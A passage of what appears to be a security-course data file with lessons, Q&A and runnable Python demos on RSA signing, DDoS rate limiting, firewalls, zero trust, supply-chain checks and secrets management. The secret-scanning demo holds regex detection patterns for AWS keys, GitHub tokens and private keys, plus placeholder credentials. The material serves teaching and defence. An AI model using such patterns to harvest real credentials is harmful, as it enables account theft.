c = pow(m, e, n); print(f"encrypt {m} with the public key -> {c}; decrypt with the private key -> {pow(c, d, n)}")
import hashlib
msg = b"transfer 100 to bob"
h = int.from_bytes(hashlib.sha256(msg).digest(), "big") % n
sig = pow(h, d, n)                   # sign: only the private key holder can do this
print("signature:", sig, "| verifies:", pow(sig, e, n) == h)
tampered = int.from_bytes(hashlib.sha256(b"transfer 9999 to eve").digest(), "big") % n
print("tampered message verifies:", pow(sig, e, n) == tampered)`,run:true}],
q:[{q:"How does SSH key authentication work?",a:`<p>You generate a key pair and put the public key in the server's ~/.ssh/authorized_keys. When connecting, after the encrypted channel is set up, the client signs its login request and this session's identifier with its private key; the server checks the signature with the stored public key. The private key never leaves your machine (ideally protected by a passphrase or hardware key). The client also verifies the server's host key against known_hosts.</p>`,
 f:[["What does the 'host key changed' warning mean?","The server's key differs from the one recorded earlier: a reinstall, or a man-in-the-middle; verify before accepting."]]}],
fx:{0:[["Both sides now have the same secret number. Do you use it as the AES key, just as it is?","No. First it goes through a key derivation function such as HKDF, which works with a hash. The number is the result of a calculation, so its bits aren't all equally random, and an AES key should look completely random. You also need several keys: TLS takes a separate one for each direction. The function makes them all from the one secret, and nobody can work out one from another."]]}});

MORE({id:"sec.ddos",
deep:`<p><b>Attack layers:</b> volumetric (UDP floods, amplification via DNS/NTP/memcached reflecting traffic at the victim, measured in Tbps), protocol (SYN floods exhausting connection tables; mitigated by SYN cookies), and application layer (HTTP floods of expensive requests, slowloris holding connections open). <b>Defences:</b> absorb at the edge (anycast CDNs/scrubbing: Cloudflare, AWS Shield, Akamai), rate limiting and bot management, caching to keep load off origins, autoscaling with limits, timeouts and connection caps, making expensive endpoints cheap or authenticated, and keeping origin IPs private so attackers can't bypass the CDN.</p>`,
ex:[{t:"Per-IP token bucket rate limiting for a login endpoint",code:R`class TokenBucket:
    def __init__(self, rate, capacity): self.rate, self.capacity, self.tokens, self.t = rate, capacity, capacity, 0.0
    def allow(self, now):
        self.tokens = min(self.capacity, self.tokens + (now - self.t) * self.rate); self.t = now
        if self.tokens >= 1: self.tokens -= 1; return True
        return False
buckets = {}
def login_attempt(ip, now):
    b = buckets.setdefault(ip, TokenBucket(rate=0.2, capacity=5))        # 5 burst, then 1 per 5 s
    return "ok" if b.allow(now) else "429"
attacker = [login_attempt("198.51.100.66", t * 0.1) for t in range(30)]     # 10 requests/s
user = [login_attempt("203.0.113.5", t * 20) for t in range(3)]
print("attacker:", attacker.count("ok"), "allowed,", attacker.count("429"), "rejected")
print("normal user:", user)`,run:true}],
q:[{q:"What is a reflection/amplification attack?",a:`<p>The attacker sends small requests with the victim's spoofed source IP to open servers (DNS resolvers, NTP, memcached) whose responses are much larger; the servers "reflect" amplified traffic at the victim. Memcached amplification reached factors over 50,000x. Mitigations: network operators filtering spoofed traffic (BCP 38), closing open reflectors, and absorbing traffic at large anycast networks.</p>`,
 f:[["Why does UDP make spoofing easy?","There's no handshake, so the server responds without verifying the source address."]]}],
fx:{0:[["50,000 addresses try one password each, every time for a different account. Neither of your limits notices it. What does?","The total: on a normal day, perhaps one login in ten fails, and now it's nine. An alarm on this share catches what no single counter sees. While it lasts, I ask for a code by email on every new device. Afterwards, I look at the new devices that had the right password: the attacker may know it, so I end those sessions, and these people need a new password."]]}});

MORE({id:"sec.firewall",
deep:`<p><b>Layers of network control:</b> host firewalls (iptables/nftables, Windows Firewall), cloud security groups and network ACLs, network firewalls and next-gen firewalls (application awareness, intrusion prevention), web application firewalls (WAF: block SQLi/XSS patterns, bots, rate limits at L7), VPNs (WireGuard, IPsec) and bastion hosts or identity-aware proxies for admin access. Principles: default deny, minimal open ports, segmentation (separate tiers and environments), egress filtering (limit what compromised servers can reach), and logging of denied traffic.</p>`,
ex:[{t:"A stateful firewall: first matching rule wins, replies allowed",code:R`import ipaddress
rules = [("allow", "tcp", "0.0.0.0/0", 443), ("allow", "tcp", "10.0.0.0/8", 22), ("deny", "any", "0.0.0.0/0", None)]
conntrack = set()
def inbound(proto, src, sport, dport):
    if (proto, src, sport, dport) in conntrack: return "ALLOW (reply to an outbound connection)"
    for action, p, net, port in rules:
        if p in (proto, "any") and ipaddress.ip_address(src) in ipaddress.ip_network(net) and port in (dport, None):
            return action.upper() + f" (rule {action} {p} {net} {port})"
def outbound(proto, dst, dport, sport): conntrack.add((proto, dst, dport, sport))
print(inbound("tcp", "203.0.113.9", 50000, 443))
print(inbound("tcp", "203.0.113.9", 50001, 22))
print(inbound("tcp", "10.2.3.4", 50002, 22))
outbound("tcp", "151.101.1.69", 443, 41000)                 # server fetches a package
print(inbound("tcp", "151.101.1.69", 443, 41000))
print(inbound("udp", "198.51.100.1", 53, 41001))`,run:true}],
q:[{q:"Why filter outbound (egress) traffic from servers?",a:`<p>If a server is compromised, egress filtering limits what the attacker can do: exfiltrate data, download tools, contact command-and-control servers, or reach internal systems. Allow only required destinations (package mirrors, specific APIs) through a proxy or NAT with logging.</p>`,
 f:[["What's the operational cost?","Maintaining allow-lists as dependencies change; an egress proxy with logging makes it manageable."]]}],
fx:{0:[["A colleague opens the database to the internet for a quick test and forgets it. How do you find out?","A program has to look, after every change and at least once a day. It reads all the rules in the cloud account and finds each one that lets the whole internet reach a port such as 5432. A second check knocks on our own addresses from outside, because what counts is what really answers. The program closes such a rule at once: an email can lie unread all weekend."]]}});

MORE({id:"sec.zerotrust",
deep:`<p><b>Principles:</b> never trust based on network location; verify explicitly (strong user identity with MFA, device identity and health, context); least-privilege access per application, granted just-in-time; assume breach (segment, encrypt everywhere, monitor continuously). <b>Implementations:</b> identity-aware proxies (Google BeyondCorp, Cloudflare Access, Zscaler) in front of internal apps instead of a VPN; service-to-service mTLS with workload identities (SPIFFE, service meshes); device management (MDM) feeding posture signals; continuous evaluation instead of one login per day.</p>`,
ex:[{t:"A zero-trust access decision combining identity, device and context",code:R`def decide(req):
    reasons = []
    if not req["mfa"]: reasons.append("no MFA")
    if not req["device_managed"]: reasons.append("unmanaged device")
    if req["os_patch_age_days"] > 30: reasons.append("OS not patched")
    if req["app"] not in req["groups_allowed_apps"]: reasons.append("not entitled to this app")
    if req["risk"] == "high": reasons.append("risky sign-in (impossible travel)")
    if not reasons: return "ALLOW (session re-evaluated continuously)"
    if reasons == ["unmanaged device"] and req["app_sensitivity"] == "low": return "ALLOW read-only via browser isolation"
    return "DENY: " + ", ".join(reasons)
base = {"mfa": True, "device_managed": True, "os_patch_age_days": 5, "app": "wiki", "groups_allowed_apps": {"wiki", "jira"}, "risk": "low", "app_sensitivity": "low"}
print(decide(base))
print(decide({**base, "device_managed": False}))
print(decide({**base, "app": "payroll"}))
print(decide({**base, "mfa": False, "risk": "high"}))`,run:true}],
q:[{q:"How does zero trust apply to service-to-service traffic inside a cluster?",a:`<p>Each workload gets a cryptographic identity (SPIFFE IDs, certificates issued automatically); services authenticate each other with mTLS and authorise calls by identity (service A may call service B's /orders endpoint), typically enforced by a service mesh or sidecars, rather than trusting anything inside the network. Traffic is encrypted even internally.</p>`,
 f:[["What problem does this solve that network policies alone don't?","Network rules identify traffic by IP, which changes constantly; identities stay meaningful and are cryptographically verified."]]}],
fx:{0:[["Somebody is dismissed at noon, while they're logged in everywhere. When are they really out?","At best with their next click, because every request is checked again. But if the login service hears of it only in the evening, or a pass is valid for an hour, the doors stay open that long. With many VPNs, an open connection even stays until it runs out or somebody cuts it. And files on the laptop stay there, so the company has to lock or wipe it."]]}});

MORE({id:"sec.supply",
deep:`<p><b>Risks:</b> malicious packages (typosquatting, dependency confusion between internal and public names, hijacked maintainer accounts), vulnerable dependencies, compromised build systems (SolarWinds), malicious updates (the xz backdoor, 2024), and leaked CI secrets. <b>Defences:</b> lockfiles with hashes, pinned versions and reviewed updates (Dependabot/Renovate), vulnerability scanning (pip-audit, npm audit, OSV), private registries/mirrors with namespace reservations, minimal dependencies, SBOMs (software bill of materials), signed artefacts and provenance (Sigstore/cosign, SLSA levels), least-privilege CI tokens and pinned CI actions by commit SHA.</p>`,
ex:[{t:"Verifying downloads against lockfile hashes (what pip --require-hashes does)",code:R`import hashlib
lockfile = {"requests-2.32.3.tar.gz": hashlib.sha256(b"genuine requests source").hexdigest(),
            "urllib3-2.2.3.tar.gz": hashlib.sha256(b"genuine urllib3 source").hexdigest()}
downloads = {"requests-2.32.3.tar.gz": b"genuine requests source",
             "urllib3-2.2.3.tar.gz": b"genuine urllib3 source + malicious payload"}
for name, data in downloads.items():
    ok = hashlib.sha256(data).hexdigest() == lockfile[name]
    print(f"{name:25} {'OK' if ok else 'HASH MISMATCH: refuse to install'}")
popular = {"requests", "numpy", "django", "urllib3"}
def lev(a, b):
    prev = list(range(len(b) + 1))
    for i, ca in enumerate(a, 1):
        cur = [i]
        for j, cb in enumerate(b, 1): cur.append(min(prev[j] + 1, cur[j - 1] + 1, prev[j - 1] + (ca != cb)))
        prev = cur
    return prev[-1]
for pkg in ("reqeusts", "numpy", "djang0", "requests2"):
    near = [p for p in popular if 0 < lev(pkg, p) <= 2]
    print(f"{pkg:10} {'possible typosquat of ' + str(near) if near else 'ok'}")`,run:true}],
q:[{q:"What is dependency confusion and how do you prevent it?",a:`<p>An attacker publishes a public package with the same name as your internal one but a higher version; build tools configured to check both registries pick the public, malicious one. Prevent with scoped/namespaced packages (@company/...), configuring installers to use only your private registry (which proxies public packages), reserving your names publicly, and pinning with hashes.</p>`,
 f:[["Why pin GitHub Actions to commit SHAs instead of tags?","Tags can be moved to point at malicious code; a full commit SHA is immutable."]]}],
fx:{0:[["The author of a package that you need gives up. There will be no more updates. What do you do?","Nothing breaks today, so I have time, but not forever: the next hole stays open. First I check whether somebody else is taking over. I look at them closely, because a tired author is also a way in for attackers: that's how the back door got into xz. Otherwise, I look for another package. If I need only two of its functions, I write them myself and throw it out."]]}});

CON({id:"sec.secrets",d:"sec",lv:2,after:"sec.supply",n:"Secrets management",
eli5:`Passwords and API keys are like house keys. You don't tape them to the front door (put them in code), you don't hand copies to everyone, and you change the locks if one goes missing. A secrets manager is the locked key cabinet with a log of who took which key.`,
body:`<ul><li><b>Never in source code</b> or container images; git history keeps them forever. Use pre-commit hooks and scanners (gitleaks, GitHub secret scanning with push protection).</li>
<li><b>Store</b> in a secrets manager (HashiCorp Vault, AWS Secrets Manager/SSM Parameter Store, GCP Secret Manager, Azure Key Vault), encrypted with KMS keys, with access controlled by IAM and audited.</li>
<li><b>Deliver</b> at runtime: injected as environment variables or mounted files by the platform (Kubernetes secrets via external-secrets/CSI driver), or fetched by the app with its workload identity.</li>
<li><b>Prefer no secret at all:</b> workload identity and OIDC federation replace long-lived cloud keys; IAM database authentication.</li>
<li><b>Rotate</b> regularly and automatically; dynamic secrets (Vault issues short-lived database credentials per service).</li>
<li><b>If one leaks:</b> revoke/rotate first, then check access logs for misuse, then remove it from history and find out how it leaked.</li>
<li><b>Envelope encryption:</b> data encrypted with a data key, which is itself encrypted by a key-encryption key (KEK) that stays in a KMS/HSM.</li></ul>`,
keys:["No secrets in code, images or logs; scan for them.","Central secrets manager + IAM + audit logs.","Prefer workload identity and short-lived credentials.","Leaked? Rotate first, investigate second."],
q:[{q:"A developer accidentally pushed an AWS access key to a public GitHub repo. What do you do?",a:`<p>Immediately deactivate and delete the key (bots find exposed keys within minutes), then review CloudTrail for activity by that key (new users, instances for crypto-mining, data access) and contain anything found. Rotate any other credentials possibly exposed, remove the key from git history (and accept it's public forever), and fix the root cause: switch to roles/OIDC, add secret scanning with push protection and pre-commit hooks.</p>`,
 f:[["Why isn't deleting the commit enough?","Forks, clones, caches and scanning bots may already have it; only revocation makes it useless."]]},
 {q:"What is envelope encryption and why is it used?",a:`<p>Data is encrypted with a randomly generated data key (fast, local symmetric encryption); the data key is then encrypted with a key-encryption key (KEK) that never leaves the KMS/HSM, and the encrypted data key is stored next to the data. Benefits: large data never goes to KMS, the KEK stays in hardware, rotating it only requires re-encrypting small data keys, and access to decrypt is controlled and audited by KMS.</p>`,
 f:[["What does 'crypto-shredding' mean?","Deleting the key that encrypts some data, making the data permanently unreadable, which is useful for erasure requests."]]},
 {q:"Are Kubernetes Secrets secure?",a:`<p>By default they're only base64-encoded in etcd, readable by anyone with RBAC access to secrets in the namespace (or to etcd backups). Harden by enabling encryption at rest with a KMS provider, tight RBAC, avoiding exposure via environment variables in logs or crash dumps, and syncing from an external manager (External Secrets Operator, Secrets Store CSI driver) with rotation.</p>`,
 f:[["Mounted files or environment variables?","Mounted files can be updated on rotation without restarts and are less likely to leak into logs or child processes."]]}],
ex:[{t:"Scanning text for leaked secrets, and envelope encryption in principle",code:R`import re, math, os, hashlib
PATTERNS = {"AWS access key": r"AKIA[0-9A-Z]{16}", "GitHub token": r"ghp_[A-Za-z0-9]{36}", "private key": r"-----BEGIN [A-Z ]*PRIVATE KEY-----"}
def entropy(s): return -sum(s.count(c) / len(s) * math.log2(s.count(c) / len(s)) for c in set(s))
code = '''db_host = "db.internal"
aws_key = "AKIAIOSFODNN7EXAMPLE"
token = "ghp_''' + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8" + '''"
password = "Zx9!kQ2#vL8@pW4$"'''
for i, line in enumerate(code.splitlines(), 1):
    for name, pat in PATTERNS.items():
        if re.search(pat, line): print(f"line {i}: {name} found")
    for literal in re.findall(r'"([^"]{12,})"', line):
        if entropy(literal) > 3.5 and not any(re.search(p, literal) for p in PATTERNS.values()):
            print(f"line {i}: high-entropy string (entropy {entropy(literal):.1f}) - possible secret")
xor = lambda data, key: bytes(b ^ key[i % len(key)] for i, b in enumerate(data))   # toy cipher for illustration only
kek = os.urandom(32)                                           # key-encryption key: lives inside KMS/HSM
data_key = os.urandom(32)
ciphertext = xor(b"customer records ...", hashlib.sha256(data_key).digest())
wrapped_key = xor(data_key, kek)                               # stored next to the data
print("stored:", ciphertext[:12].hex(), "+ wrapped data key", wrapped_key[:8].hex(), "...")
print("decrypt:", xor(ciphertext, hashlib.sha256(xor(wrapped_key, kek)).digest()))`,run:true}],
rel:{c:["cloud.iam","sec.supply","sec.hashing"]}});
